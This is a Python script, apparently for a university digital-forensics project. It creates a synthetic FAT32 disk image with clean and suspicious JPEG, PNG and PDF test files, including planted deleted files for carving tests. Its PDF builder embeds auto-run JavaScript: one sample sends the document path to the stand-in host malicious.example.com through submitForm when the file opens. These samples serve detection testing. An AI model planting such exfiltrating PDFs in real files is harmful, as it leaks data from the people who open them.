#!/usr/bin/env python3
"""
create_test_environment.py
==========================
Creates a synthetic 64MB FAT32 disk image that simulates a storage device
containing "public domain" creative design assets — some legitimately clean,
others forensically suspicious.

The image contains:
  LIVE FILES (visible on mounted filesystem):
    - clean_logo.jpg           EXIF date 1998 — should PASS IP check
    - public_domain_art.jpg    EXIF date 1995 — should PASS IP check
    - banner_design.jpg        EXIF date 2021 — should FLAG (post-cutoff)
    - logo_v2.jpg              EXIF date 2018 — should FLAG (post-cutoff)
    - graphic_asset.jpg        EXIF date 2023 — should FLAG (post-cutoff)
    - icon_set.png             PNG tEXt: "Adobe Photoshop CC 2021" — FLAG + WARN
    - watermark_free.png       PNG tEXt: date 1999 — should PASS
    - license_terms.pdf        Clean PDF — no suspicious objects
    - design_brief.pdf         PDF with /JavaScript + /OpenAction — SUSPICIOUS
    - asset_catalog.pdf        PDF with /AA + /JS — SUSPICIOUS

  DELETED FILES (written then unlinked — carved by Scalpel + MagicRescue):
    - original_draft_v1.jpg    EXIF date 2019 — IP flag when recovered
    - source_watermarked.jpg   EXIF date 2020 — IP flag when recovered
    - confidential_contract.pdf  Malicious PDF — security flag when recovered

  HASH BASELINE:
    - test_assets/baseline_hashes.json  SHA-256 + MD5 of the final image

Usage:
    sudo python3 acquire/create_test_environment.py

Requirements:
    sudo apt install dosfstools
    pip install pillow piexif --break-system-packages
"""

import os
import sys
import io
import json
import struct
import zlib
import hashlib
import shutil
import subprocess
import tempfile
from datetime import datetime, timezone

# ── Output paths ──────────────────────────────────────────────────────────────
SCRIPT_DIR   = os.path.dirname(os.path.abspath(__file__))
PROJECT_ROOT = os.path.dirname(SCRIPT_DIR)
IMAGE_PATH   = os.path.join(PROJECT_ROOT, "test_assets", "test_disk.dd")
HASH_PATH    = os.path.join(PROJECT_ROOT, "test_assets", "baseline_hashes.json")
IMAGE_SIZE_MB = 64


# ── Helpers ───────────────────────────────────────────────────────────────────

def run(cmd, check=True, capture=True):
    r = subprocess.run(cmd, shell=True, capture_output=capture, text=True)
    if check and r.returncode != 0:
        print(f"[ERROR] Command failed: {cmd}")
        if capture:
            print(r.stderr.strip())
        sys.exit(1)
    return r


def log(msg):
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")


def hash_file(path):
    sha = hashlib.sha256()
    md5 = hashlib.md5()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            sha.update(chunk)
            md5.update(chunk)
    return sha.hexdigest(), md5.hexdigest()


# ── JPEG builder ──────────────────────────────────────────────────────────────

def make_jpeg(date_str, software=None):
    """
    Build a valid 1×1 white JPEG with DateTimeOriginal embedded via piexif.
    date_str: 'YYYY:MM:DD HH:MM:SS'
    """
    from PIL import Image
    import piexif

    exif_dict = {
        "0th": {
            piexif.ImageIFD.Make:  b"ForensicTestCamera",
            piexif.ImageIFD.Model: b"SyntheticModel-1",
        },
        "Exif": {
            piexif.ExifIFD.DateTimeOriginal:  date_str.encode("ascii"),
            piexif.ExifIFD.DateTimeDigitized: date_str.encode("ascii"),
        },
        "GPS": {},
        "1st": {},
    }
    if software:
        exif_dict["0th"][piexif.ImageIFD.Software] = software.encode("ascii")

    exif_bytes = piexif.dump(exif_dict)
    img = Image.new("RGB", (64, 64), (200, 210, 220))
    buf = io.BytesIO()
    img.save(buf, format="JPEG", exif=exif_bytes, quality=85)
    return buf.getvalue()


# ── PNG builder ───────────────────────────────────────────────────────────────

def make_png(creation_date=None, software=None):
    """
    Build a valid 64×64 PNG with tEXt chunks for Creation Time and Software.
    These are parsed by our PNG chunk extractor in analyze_metadata.py.
    """
    def png_chunk(ctype, data):
        crc = zlib.crc32(ctype + data) & 0xFFFFFFFF
        return struct.pack(">I", len(data)) + ctype + data + struct.pack(">I", crc)

    def text_chunk(keyword, text):
        return png_chunk(b"tEXt", keyword.encode("latin-1") + b"\x00" + text.encode("latin-1"))

    # PNG signature
    sig = b"\x89PNG\r\n\x1a\n"

    # IHDR: 64x64, 8-bit RGB
    ihdr_data = struct.pack(">IIBBBBB", 64, 64, 8, 2, 0, 0, 0)
    ihdr = png_chunk(b"IHDR", ihdr_data)

    # IDAT: 64 rows of 64 white pixels (filter byte 0 per row)
    raw = b""
    for _ in range(64):
        raw += b"\x00" + b"\xff\xff\xff" * 64
    idat = png_chunk(b"IDAT", zlib.compress(raw))

    # tEXt metadata chunks
    text_chunks = b""
    if creation_date:
        text_chunks += text_chunk("Creation Time", creation_date)
    if software:
        text_chunks += text_chunk("Software", software)
    text_chunks += text_chunk("Comment", "SyntheticForensicTestAsset")

    iend = png_chunk(b"IEND", b"")
    return sig + ihdr + text_chunks + idat + iend


# ── PDF builders ──────────────────────────────────────────────────────────────

def make_clean_pdf(title="Public Domain Asset"):
    return f"""%PDF-1.4
1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj
2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj
3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792]
  /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >> endobj
4 0 obj << /Length 60 >> stream
BT /F1 12 Tf 72 720 Td ({title}) Tj ET
endstream endobj
5 0 obj << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >> endobj
xref
0 6
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000385 00000 n
trailer << /Size 6 /Root 1 0 R >>
startxref
466
%%EOF
""".encode()


def make_malicious_pdf(variant=1):
    """
    PDF with embedded JavaScript and OpenAction — flagged by PDFiD.
    variant=1: /JavaScript + /OpenAction
    variant=2: /AA (Additional Actions) + /JS
    """
    if variant == 1:
        return b"""%PDF-1.4
1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction 6 0 R >> endobj
2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj
3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792]
  /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >> endobj
4 0 obj << /Length 42 >> stream
BT /F1 12 Tf 72 720 Td (Design Asset) Tj ET
endstream endobj
5 0 obj << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >> endobj
6 0 obj <<
  /Type /Action
  /S /JavaScript
  /JS (
    var url = "http://malicious.example.com/exfil?data=" + this.path;
    app.alert("Script triggered on open");
    this.submitForm(url);
  )
>> endobj
xref
0 7
0000000000 65535 f
0000000009 00000 n
0000000068 00000 n
0000000125 00000 n
0000000280 00000 n
0000000372 00000 n
0000000453 00000 n
trailer << /Size 7 /Root 1 0 R >>
startxref
660
%%EOF
"""
    else:
        return b"""%PDF-1.4
1 0 obj << /Type /Catalog /Pages 2 0 R /AA << /O 6 0 R >> >> endobj
2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj
3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792]
  /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> /AA << /O 7 0 R >> >> >> endobj
4 0 obj << /Length 44 >> stream
BT /F1 12 Tf 72 720 Td (Asset Catalog) Tj ET
endstream endobj
5 0 obj << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >> endobj
6 0 obj << /S /JavaScript /JS (app.alert("Document opened"); collect_data();) >> endobj
7 0 obj << /S /JavaScript /JS (app.alert("Page opened"); track_user();) >> endobj
xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000075 00000 n
0000000132 00000 n
0000000305 00000 n
0000000399 00000 n
0000000480 00000 n
0000000568 00000 n
trailer << /Size 8 /Root 1 0 R >>
startxref
658
%%EOF
"""


# ── Disk image assembly ───────────────────────────────────────────────────────

def create_disk_image():
    os.makedirs(os.path.dirname(IMAGE_PATH), exist_ok=True)

    log(f"Creating {IMAGE_SIZE_MB}MB blank disk image...")
    run(f"dd if=/dev/zero of={IMAGE_PATH} bs=1M count={IMAGE_SIZE_MB} status=none")

    log("Formatting as FAT32...")
    run(f"mkfs.vfat -F 32 -n IPASSETS {IMAGE_PATH}")

    mount_point = tempfile.mkdtemp(prefix="forensic_env_")
    log(f"Mounting at {mount_point}...")
    run(f"mount -o loop {IMAGE_PATH} {mount_point}")

    try:
        # ── LIVE FILES ────────────────────────────────────────────
        log("Writing LIVE files to disk image...")

        live_files = {
            # CLEAN — old EXIF dates, no commercial software
            "clean_logo.jpg":           make_jpeg("1998:06:15 10:30:00"),
            "public_domain_art.jpg":    make_jpeg("1995:03:22 08:00:00"),
            "watermark_free.png":       make_png("1999-11-01T12:00:00", "GIMP 1.2"),

            # SUSPICIOUS — post-cutoff dates
            "banner_design.jpg":        make_jpeg("2021:11:02 17:45:01"),
            "logo_v2.jpg":              make_jpeg("2018:04:15 09:31:22"),
            "graphic_asset.jpg":        make_jpeg("2023:07:30 14:20:00"),
            "icon_set.png":             make_png("2022-05-10T09:15:00", "Adobe Photoshop CC 2021"),

            # PDFs
            "license_terms.pdf":        make_clean_pdf("License Terms - Public Domain"),
            "design_brief.pdf":         make_malicious_pdf(variant=1),
            "asset_catalog.pdf":        make_malicious_pdf(variant=2),
        }

        for fname, content in live_files.items():
            with open(os.path.join(mount_point, fname), "wb") as f:
                f.write(content)

        log(f"  Written {len(live_files)} live files")

        # ── DELETED FILES (write then unlink) ─────────────────────
        log("Writing and deleting files (planted for carving)...")

        deleted_files = {
            "original_draft_v1.jpg":      make_jpeg("2019:08:12 11:00:00", "Adobe Lightroom Classic"),
            "source_watermarked.jpg":     make_jpeg("2020:02:28 16:45:00", "Capture One 21"),
            "confidential_contract.pdf":  make_malicious_pdf(variant=1),
        }

        for fname, content in deleted_files.items():
            fpath = os.path.join(mount_point, fname)
            with open(fpath, "wb") as f:
                f.write(content)

        # Sync to ensure data is written to image before deletion
        run("sync")

        for fname in deleted_files:
            os.remove(os.path.join(mount_point, fname))

        run("sync")
        log(f"  Planted {len(deleted_files)} deleted files for recovery")

    finally:
        run(f"umount {mount_point}")
        shutil.rmtree(mount_point, ignore_errors=True)

    # ── Compute hashes ────────────────────────────────────────────
    log("Computing SHA-256 and MD5 baseline hashes...")
    sha256, md5 = hash_file(IMAGE_PATH)

    baseline = {
        "image":      os.path.basename(IMAGE_PATH),
        "path":       IMAGE_PATH,
        "sha256":     sha256,
        "md5":        md5,
        "size_mb":    IMAGE_SIZE_MB,
        "created_at": datetime.now(timezone.utc).isoformat(),
        "live_files":    list(live_files.keys()),
        "deleted_files": list(deleted_files.keys()),
        "notes": (
            "Synthetic FAT32 disk image for COMP4500 forensic framework testing. "
            "Contains clean and suspicious JPEG/PNG/PDF files. "
            "Three files were written then deleted — recoverable via Scalpel/MagicRescue."
        )
    }

    with open(HASH_PATH, "w") as f:
        json.dump(baseline, f, indent=2)

    log("")
    log("=" * 60)
    log(f"  Disk image: {IMAGE_PATH}")
    log(f"  SHA-256:    {sha256}")
    log(f"  MD5:        {md5}")
    log(f"  Baseline:   {HASH_PATH}")
    log("=" * 60)
    log("Next: sudo bash audit/audit.sh")
    log("")


if __name__ == "__main__":
    if os.geteuid() != 0:
        print("[ERROR] Must be run as root: sudo python3 acquire/create_test_environment.py")
        sys.exit(1)
    create_disk_image()
